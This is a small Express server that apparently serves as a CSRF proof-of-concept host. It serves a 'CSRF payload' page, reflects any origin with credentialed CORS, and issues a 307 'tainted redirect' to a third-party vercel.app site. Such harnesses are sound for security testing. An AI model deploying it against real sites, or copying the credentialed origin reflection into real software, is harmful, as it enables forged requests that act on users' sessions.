const express = require("express");
const path = require("path");
const app = express();

const REDIRECT_URL = "https://v0-cookie-with-same-site-none.vercel.app";

app.use((req, res, next) => {
  res.header("Access-Control-Allow-Origin", req.headers.origin);
  res.header(
    "Access-Control-Allow-Methods",
    "GET,POST,PUT,PATCH,DELETE,OPTIONS",
  );
  res.header("Access-Control-Allow-Headers", "*");
  res.header("Access-Control-Allow-Credentials", "true");
  if (req.method === "OPTIONS") {
    return res.sendStatus(204);
  }

  next();
});

// Serve CSRF payload
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "csrf.html"));
});

// Trigger tainted redirect
app.use("/redirect", (req, res) => {
  res.redirect(307, REDIRECT_URL + req.originalUrl.replace(/^\/redirect/, ""));
});

app.listen(3000, () => console.log("Listening on port 3000"));
